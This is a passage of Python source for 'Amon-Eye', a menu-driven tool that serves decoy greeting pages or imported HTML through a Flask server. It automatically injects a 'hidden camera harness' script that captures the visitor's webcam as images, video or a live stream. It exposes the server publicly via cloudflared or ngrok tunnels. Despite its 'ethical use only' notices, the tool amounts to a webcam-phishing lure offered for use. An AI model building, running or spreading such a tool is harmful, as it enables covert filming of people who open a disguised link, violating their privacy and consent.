    # Expand "~" to the user's home directory if it is present.
    source = os.path.expanduser(value)
    # Check that the file exists and is a regular file.
    if not os.path.isfile(source):
        # Print an error in red when the file does not exist.
        print(RED + f"File not found: {source}" + RESET)
        # Stop the function here.
        return
    # Check that the file has an .html or .htm extension.
    if not source.lower().endswith((".html", ".htm")):
        # Print an error in red when the file is not an HTML file.
        print(RED + "Please choose an .html file." + RESET)
        # Stop the function here.
        return
    # Read the imported HTML file using UTF-8 text encoding.
    with open(source, "r", encoding="utf-8", errors="replace") as f:
        # Store the full HTML content in a variable.
        html = f.read()
    # Add the ethical disclaimer if the imported page does not contain one.
    html, disclaimer_added = ensure_disclaimer(html)
    # Add the hidden camera harness if the page does not load camera.js.
    html, camera_added = ensure_camera(html)
    # Write the prepared HTML content into templates/index.html.
    with open(TEMPLATE_FILE, "w", encoding="utf-8") as f:
        # Save the imported showcase page.
        f.write(html)
    # Remember the name of the imported file as the active template label.
    ACTIVE_TEMPLATE = "Custom: " + os.path.basename(source)
    # Confirm the import in teal.
    print(TEAL + f"Template imported: {os.path.basename(source)}" + RESET)
    # Warn in amber when the disclaimer was added automatically.
    if disclaimer_added:
        # Tell the user that the ethical disclaimer was injected.
        print(AMBER + "Ethical disclaimer was missing: it was added automatically." + RESET)
    # Warn in amber when the camera capture script was added automatically.
    if camera_added:
        # Tell the user that the capture script was injected.
        print(AMBER + "Capture script was missing: camera.js was added automatically." + RESET)

# Show who built Amon-Eye, the social links, the tool description and the ethical reminder.
def show_about():
    # Print the tool name and version in bold red.
    print(RED + BOLD + "\nAmon-Eye v0.1" + RESET)
    # Print the author credit in teal.
    print(TEAL + "Created by Imhotek7 | The Architect" + RESET)
    # Print a blank line before the author section.
    print()
    # Print the author section title in bold teal.
    print(TEAL + BOLD + "About Imhotek7 — The Architect" + RESET)
    # Print who Imhotek7 is, in light text.
    print(TEXT + "Self-taught cybersecurity builder from Africa." + RESET)
    # Print his motto, in light text.
    print(TEXT + "\"I don't just talk. I build.\"" + RESET)
    # Print what his channel is about, in light text.
    print(TEXT + "On YouTube I explain cybersecurity, networking and ethical hacking" + RESET)
    # Finish the channel description line, in light text.
    print(TEXT + "without the boring theory — and I build tools like Amon-Eye." + RESET)
    # Print a blank line before the links.
    print()
    # Print the social links title in bold teal.
    print(TEAL + BOLD + "Find me / Join the community — Les Architectes" + RESET)
    # Print the YouTube channel link, with the label in red and the URL in light text.
    print(RED + "  YouTube  " + RESET + TEXT + YOUTUBE_URL + RESET)
    # Print the WhatsApp community link, with the label in red and the URL in light text.
    print(RED + "  WhatsApp " + RESET + TEXT + WHATSAPP_URL + RESET)
    # Print the Discord server link, with the label in red and the URL in light text.
    print(RED + "  Discord  " + RESET + TEXT + DISCORD_URL + RESET)
    # Print a blank line before the tool description.
    print()
    # Print a short description of what the tool does.
    print(TEXT + "Amon-Eye: educational camera lab — Flask server + browser getUserMedia capture." + RESET)
    # Print the three server modes in light text.
    print(TEXT + "Server modes: image capture (1 JPEG/sec), video recording (WebM) and live stream (/live)." + RESET)
    # Print the template possibilities in light text.
    print(TEXT + "Built-in templates: Default, Merry Christmas, Happy Birthday, Happy New Year." + RESET)
    # Print the import possibility in light text.
    print(TEXT + "You can also import your own index.html template from the menu." + RESET)
    # Explain the LAN and WAN server options and how other devices reach the server.
    print(TEXT + "Network: [1] LAN (0.0.0.0 + localhost), [2] WAN (localhost + cloudflared/ngrok tunnel). HTTPS is on by default [8]." + RESET)
    # Print the ethical reminder in amber.
    print(AMBER + "Ethical use only: your own devices or explicit consent." + RESET)

# Main menu loop: show the menu and run the chosen action.
def main():
    # Play the full startup animation once when the program starts.
    play_intro()
    # Show the menu for the first time without clearing the intro.
    show_menu()
    # Repeat forever until the user chooses to exit.
    while True:
        # Ask the user to type a choice, remove spaces and convert it to lowercase.
        choice = input(RED + BOLD + "amon@eye" + MUTED + " $" + RESET + " ").strip().lower()
        # Start the LAN server if the user chose option 1.
        if choice == "1":
            # Show the mode submenu, then launch the LAN Flask server with its animation.
            start_server_flow()
        # Start the WAN server if the user chose option 2.
        elif choice == "2":
            # Choose cloudflared or ngrok, then start localhost + tunnel.
            start_wan_flow()
        # List the captures if the user chose option 3.
        elif choice == "3":
            # Show the last captured files.
            list_captures()
        # Change the port if the user chose option 4.
        elif choice == "4":
            # Ask for a new port number.
            change_port()
        # Change the capture folder if the user chose option 5.
        elif choice == "5":
            # Ask for a new capture directory.
            change_capture_dir()
        # Change the showcase template if the user chose option 6.
        elif choice == "6":
            # Show the built-in templates and apply the chosen one.
            change_template()
        # Import a custom template if the user chose option 7.
        elif choice == "7":
            # Ask for an HTML file and install it as the showcase page.
            import_template()
        # Turn the self-signed HTTPS server on or off if the user chose option 8.
        elif choice == "8":
            # Generate the certificate if needed, then switch the URL scheme.
            toggle_https()
        # Show the About block if the user chose option a.
        elif choice == "a":
            # Print the about text.
            show_about()
        # Exit the program if the user chose option 0.
        elif choice == "0":
            # Print a goodbye message in teal.
            print(TEAL + "Bye, Architect." + RESET)
            # Leave the infinite loop.
            break
        # Handle any other input.
        else:
            # Print an error in red for an unknown option.
            print(RED + "Invalid option. Try again." + RESET)
        # Wait for the user before showing the menu again.
        input(MUTED + "\nPress Enter to continue..." + RESET)
        # Redraw the screen and the menu for the next choice.
        draw_menu()

# Run the menu only when this file is executed directly (not when it is imported).
if __name__ == "__main__":
    # Support an optional --install-tools flag to pre-download both tunnel clients.
    if len(sys.argv) > 1 and sys.argv[1] == "--install-tools":
        # Try both official tunnel clients; each download is skipped when already present.
        for tool_name in ("cloudflared", "ngrok"):
            # Download and install the missing client (or reuse the existing one).
            ensure_tunnel_tool(tool_name)
        # Exit after preparing the tools.
        sys.exit(0)
    # Catch CTRL+C at the menu prompt to exit cleanly.
    try:
        # Start the terminal menu loop.
        main()
    # This block runs when CTRL+C interrupts the menu.
    except KeyboardInterrupt:
        # Restore the colors and show the cursor again on a new line.
        print(RESET + "\033[?25h\n" + TEAL + "Bye, Architect." + RESET)
